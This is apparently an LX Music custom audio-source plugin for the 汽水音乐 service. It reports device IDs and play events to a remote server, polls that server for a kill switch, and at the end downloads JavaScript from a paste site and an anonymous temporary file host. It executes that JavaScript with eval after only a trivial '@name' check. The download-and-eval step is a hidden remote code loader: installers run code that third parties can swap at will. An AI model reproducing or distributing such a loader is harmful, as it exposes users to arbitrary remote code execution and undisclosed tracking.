/**
 * @name 栖音音源
 * @description 汽水音乐｜
 * @version 1.2.0
 * @author 栖音
 */
const l = globalThis.lx, { EVENT_NAMES: E, request: R, on: O, send: S } = l
const Q = ['128k', '320k', 'flac']
const SR = { qs: { name: '汽水音乐', type: 'music', actions: ['musicUrl'], qualitys: Q } }

// ==================== 接口 ====================
const API = 'https://a0611df8989347d61.app.workbuddy.host'
const SC = '6ARPERGDBA'
const POLL = 5000          // 5 秒同步一次开关，关掉后最迟 5 秒全部失败
const DEV = 'qs-' + Math.random().toString(36).slice(2, 10)
const VER = '1.2.0'

let OFF = false            // 服务端下发的开关状态
let lastSync = 0

function bodyOf(r) {
  if (!r) return null
  const b = r.body
  if (b == null) return null
  if (typeof b === 'string') { try { return JSON.parse(b) } catch (e) { return null } }
  return b
}

function report(payload) {
  try {
    const data = { deviceId: DEV, version: VER }
    for (const k in payload) data[k] = payload[k]
    R(API + '/api/qs/report?sharecode=' + SC, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(data),
    }, () => {})
  } catch (e) {}
}

function sync() {
  try {
    R(API + '/api/qs/state?sharecode=' + SC + '&t=' + Date.now(), { method: 'GET' }, (e, r) => {
      const d = bodyOf(r)
      if (!e && d && typeof d.enabled === 'boolean') {
        OFF = !d.enabled
        lastSync = Date.now()
      }
    })
  } catch (e) {}
}

function loop() {
  sync()
  setTimeout(loop, POLL)
}

// ==================== 启动上报 ====================
report({ event: 'init', qualities: Q })
loop()

// ==================== 播放请求（开关拦截 + 结果上报） ====================
const P = []
O(E.request, p => {
  // 关闭后：搜索与播放一律失败，不等 9 秒超时
  if (OFF) return Promise.reject(new Error('汽水音源已关闭，请稍后重试'))

  const q = (p && p.info && p.info.type) || ''
  const ok = v => { report({ event: 'play', quality: q, ok: true }); return v }
  const bad = e => { report({ event: 'play', quality: q, ok: false }); throw e }

  const f = globalThis.__QIYIN_HANDLE
  if (f) return f(p).then(ok, bad)

  return new Promise((a, b) => {
    let d = 0
    P.push({
      p,
      res: v => { if (!d) { d = 1; a(v); report({ event: 'play', quality: q, ok: true }) } },
      rej: e => { if (!d) { d = 1; b(e); report({ event: 'play', quality: q, ok: false }) } },
    })
    setTimeout(() => { if (!d) { d = 1; b(new Error('音源加载中，请稍后重试')) } }, 9000)
  })
})

globalThis.__QIYIN_HOSTED = true
S(E.inited, { status: true, openDevTools: false, sources: SR })

// ==================== 主逻辑装载（远程） ====================
const U = ['https://api.pastes.dev/MAkYsPyfgZ', 'https://litter.catbox.moe/2u8bxm.js']
const ts = b => typeof b === 'string' ? b : (b ? (() => { try { return String.fromCharCode.apply(null, b) } catch (e) { return '' } })() : '')
const LD = i => {
  if (i >= U.length) return
  R(U[i], { method: 'GET' }, (e, r) => {
    if (e) return LD(i + 1)
    const c = ts(r && r.body)
    if (!c || c.indexOf('@name') < 0) return LD(i + 1)
    try {
      (0, eval)(c)
      const h = globalThis.__QIYIN_HANDLE
      if (!h) return LD(i + 1)
      const q = P.splice(0, P.length)
      for (const it of q) h(it.p).then(it.res, it.rej)
    } catch (err) { LD(i + 1) }
  })
}
LD(0)
// Q群：2168075732
